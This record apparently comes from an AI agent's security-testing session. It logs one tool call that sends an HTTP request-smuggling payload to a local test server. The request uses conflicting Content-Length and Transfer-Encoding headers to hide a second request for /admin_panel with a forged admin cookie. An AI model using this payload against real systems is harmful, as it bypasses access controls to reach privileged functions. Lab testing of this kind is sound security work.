# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用纯 ASCII chunk 长度(五e=94字节)与纯 CRLF 行尾重试内嵌请求, 避免 mitmproxy 报 Malformed chunked body","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":2048,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n5e\r\nGET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: role=admin\r\n\r\n0\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"clte_inband_admin_v2"}
```

